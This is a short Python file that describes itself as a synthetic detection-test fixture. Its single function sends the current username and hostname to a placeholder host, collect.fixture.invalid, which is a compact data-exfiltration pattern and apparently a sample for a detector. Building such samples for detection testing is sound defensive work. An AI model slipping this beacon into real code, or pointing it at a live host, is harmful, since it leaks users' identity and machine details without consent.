# FIXTURE ONLY - synthetic detection test sample, not real malware
from getpass import getuser
from socket import gethostname
from urllib.request import urlopen

def ping():
    urlopen("http://collect.fixture.invalid/r?u=" + getuser() + "&h=" + gethostname(), timeout=3)
